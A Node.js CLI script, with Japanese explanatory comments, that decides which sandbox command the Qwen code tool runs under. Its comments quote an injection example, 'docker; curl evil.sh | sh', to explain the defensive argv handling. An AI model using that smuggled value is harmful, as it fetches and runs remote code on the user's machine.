/**
 * @license
 * Copyright 2025 Google LLC
 * SPDX-License-Identifier: Apache-2.0
 */

//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.
// （上記は Apache License 2.0 のライセンス表記）

// 【補足】このファイルの役割: 「qwen をどのサンドボックスコマンドで包んで起動するか」を判定し、
// 結果のコマンド名（docker / podman / sandbox-exec など）を標準出力に 1 行出す小さな CLI スクリプト。
// - 判定元の優先順位: 環境変数 QWEN_SANDBOX → ユーザー設定 ~/.qwen/settings.json の sandbox
//   → カレントから親へ遡って見つけた .qwen/.env または .env の QWEN_SANDBOX。
// - 終了コード 0 = サンドボックスを使う（コマンド名を出力）、1 = 使わない／使えない。
// - 呼び出し元: scripts/start.js（npm start 時に起動方法を決める）、scripts/build.js と
//   scripts/build_sandbox.js（-q で「コンテナを作れるか」だけ確認）。
//   テストは scripts/tests/sandbox-command.test.js。
// - Java でいう「main だけの小さなユーティリティ」で、結果は終了コードと stdout で返す。

import { execFileSync } from 'node:child_process';
import { existsSync, readFileSync } from 'node:fs';
import path from 'node:path';
const { join, dirname } = path;
import stripJsonComments from 'strip-json-comments';
import os from 'node:os';
import yargs from 'yargs';
import { hideBin } from 'yargs/helpers';
import dotenv from 'dotenv';
import { bootstrapHomeEnv, resolvePath } from './lib/qwen-home-bootstrap.js';

// 【補足】-q / --quiet を付けると判定結果を出力せず、終了コードだけで成否を伝える。
const argv = yargs(hideBin(process.argv)).option('q', {
  alias: 'quiet',
  type: 'boolean',
  default: false,
}).argv;

let qwenSandbox = process.env.QWEN_SANDBOX;

// 【補足】QWEN_HOME などホームディレクトリ関連の環境変数を本体 CLI と同じ規則で初期化する
// （scripts/lib/qwen-home-bootstrap.js）。これがないと設定ファイルの場所が CLI 本体とずれる。
bootstrapHomeEnv();

// 【補足】環境変数で指定がなければ、ユーザー設定ファイルの sandbox を見る。
// settings.json はコメント付き JSON を許すため、strip-json-comments でコメントを除去してから
// JSON.parse する。
if (!qwenSandbox) {
  const configDir = process.env.QWEN_HOME
    ? resolvePath(process.env.QWEN_HOME)
    : join(os.homedir(), '.qwen');
  const userSettingsFile = join(configDir, 'settings.json');
  if (existsSync(userSettingsFile)) {
    const settings = JSON.parse(
      stripJsonComments(readFileSync(userSettingsFile, 'utf-8')),
    );
    if (settings.sandbox) {
      qwenSandbox = settings.sandbox;
    }
  }
}

if (!qwenSandbox) {
  // Walk up from cwd to find a project-level .env. Parse manually and copy
  // only QWEN_SANDBOX — calling dotenv.config() here would inject every key,
  // including QWEN_HOME / QWEN_RUNTIME_DIR that the main CLI hard-blocks via
  // PROJECT_ENV_HARDCODED_EXCLUSIONS. A project file must not be able to
  // redirect global state through this back door.
  //
  // 日本語
  // カレントディレクトリから親へ遡り、プロジェクト単位の .env を探す。手動でパースして
  // QWEN_SANDBOX だけをコピーする。ここで dotenv.config() を呼ぶと全キーが注入されてしまい、
  // 本体 CLI が PROJECT_ENV_HARDCODED_EXCLUSIONS で読み込みを禁止している QWEN_HOME /
  // QWEN_RUNTIME_DIR まで入ってしまう。プロジェクト内のファイルがこの裏口を使って
  // グローバルな状態（設定の保存先など）を差し替えられてはならない。
  // 【補足】.qwen/.env を .env より優先し、最初に見つかったディレクトリで探索を打ち切る。
  // ルート（dirname が自分自身を返す）に達したら終了。既に process.env に QWEN_SANDBOX の
  // キーがあれば（空文字でも）上書きしない（Object.hasOwn で「キーの有無」を判定）。
  let currentDir = process.cwd();
  while (true) {
    const qwenEnv = join(currentDir, '.qwen', '.env');
    const regularEnv = join(currentDir, '.env');
    let candidate = null;
    if (existsSync(qwenEnv)) {
      candidate = qwenEnv;
    } else if (existsSync(regularEnv)) {
      candidate = regularEnv;
    }
    if (candidate) {
      try {
        const parsed = dotenv.parse(readFileSync(candidate, 'utf-8'));
        if (
          parsed.QWEN_SANDBOX &&
          !Object.hasOwn(process.env, 'QWEN_SANDBOX')
        ) {
          process.env.QWEN_SANDBOX = parsed.QWEN_SANDBOX;
        }
      } catch (_e) {
        // Match dotenv's quiet-mode behavior used elsewhere.
        // （他所で使っている dotenv の quiet モードと同じく、読み込み失敗は黙って無視する）
      }
      break;
    }
    const parentDir = dirname(currentDir);
    if (parentDir === currentDir) {
      break;
    }
    currentDir = parentDir;
  }
  qwenSandbox = process.env.QWEN_SANDBOX;
}

qwenSandbox = (qwenSandbox || '').trim().toLowerCase();
// 【補足】旧方式の「CLI 全体を bubblewrap（bwrap）で包む」サンドボックスは廃止済み。
// 古い設定が残っている場合は、新しい tools.executionSandbox 設定への移行を促して異常終了する。
if (
  qwenSandbox === 'bwrap' ||
  process.env.SANDBOX?.trim().toLowerCase() === 'bwrap'
) {
  console.error(
    'Whole-CLI bwrap has been removed. Configure tools.executionSandbox in User or System settings and restart outside the old sandbox.',
  );
  process.exit(1);
}

const commandExists = (cmd) => {
  // Pass `cmd` as a separate argv element (never interpolated into a shell
  // command string) so a malicious QWEN_SANDBOX value such as
  // `docker; curl evil.sh | sh` cannot inject extra commands.
  //
  // 日本語
  // `cmd` はシェルのコマンド文字列に埋め込まず、独立した argv 要素として渡す。
  // こうすることで、悪意ある QWEN_SANDBOX の値（例: `docker; curl evil.sh | sh`）で
  // 余計なコマンドを注入（コマンドインジェクション）されるのを防ぐ。
  // 【補足】指定コマンドが PATH 上に存在するかを確認するヘルパー。見つからなければ
  // execFileSync が例外を投げるので、それを false に変換する。Windows では「.exe」付きでも再確認する。
  const check = (candidate) => {
    if (os.platform() === 'win32') {
      // Use 'where.exe' (not 'where') because PowerShell aliases 'where' to
      // 'Where-Object', which breaks command detection.
      // （'where' ではなく 'where.exe' を使う。PowerShell では 'where' が 'Where-Object' の
      // エイリアスになっており、コマンド検出が壊れるため）
      execFileSync('where.exe', [candidate], { stdio: 'ignore' });
    } else {
      // 'command -v' is a POSIX shell builtin, so it must run inside a shell.
      // Bind the candidate to $1 rather than splicing it into the script text.
      // Use an absolute '/bin/sh' (matching execSync's default) so a
      // PATH-controlled 'sh' from an untrusted project cannot be run here.
      //
      // 日本語
      // 'command -v' は POSIX シェルの組み込みコマンドなので、シェル内で実行する必要がある。
      // 候補名はスクリプト本文に連結せず、位置引数 $1 として渡す。
      // また絶対パス '/bin/sh'（execSync のデフォルトと同じ）を使い、信頼できないプロジェクトが
      // PATH を操作して用意した偽の 'sh' が実行されないようにする。
      execFileSync('/bin/sh', ['-c', 'command -v "$1"', 'sh', candidate], {
        stdio: 'ignore',
      });
    }
  };
  try {
    check(cmd);
    return true;
  } catch {
    if (os.platform() === 'win32' && !cmd.endsWith('.exe')) {
      try {
        check(`${cmd}.exe`);
        return true;
      } catch {
        return false;
      }
    }
    return false;
  }
};

// 【補足】QWEN_SANDBOX の値に応じて使うコマンドを決める。
// 1. '1' / 'true' → docker を優先し、なければ podman。どちらもなければエラー終了。
// 2. '0' / 'false' 以外の文字列 → その値自体をコマンド名とみなし、存在確認する。
// 3. 未指定・'0'・'false' → macOS のみ、SEATBELT_PROFILE が 'none' でなければ
//    OS 標準の sandbox-exec（Seatbelt）を使う。それ以外は「サンドボックスなし」で終了コード 1。
let command = '';
if (['1', 'true'].includes(qwenSandbox)) {
  if (commandExists('docker')) {
    command = 'docker';
  } else if (commandExists('podman')) {
    command = 'podman';
  } else {
    console.error(
      'ERROR: install docker or podman or specify command in QWEN_SANDBOX',
    );
    process.exit(1);
  }
} else if (qwenSandbox && !['0', 'false'].includes(qwenSandbox)) {
  if (commandExists(qwenSandbox)) {
    command = qwenSandbox;
  } else {
    console.error(
      `ERROR: missing sandbox command '${qwenSandbox}' (from QWEN_SANDBOX)`,
    );
    process.exit(1);
  }
} else {
  if (os.platform() === 'darwin' && process.env.SEATBELT_PROFILE !== 'none') {
    if (commandExists('sandbox-exec')) {
      command = 'sandbox-exec';
    } else {
      process.exit(1);
    }
  } else {
    process.exit(1);
  }
}

if (!argv.q) {
  console.log(command);
}
process.exit(0);
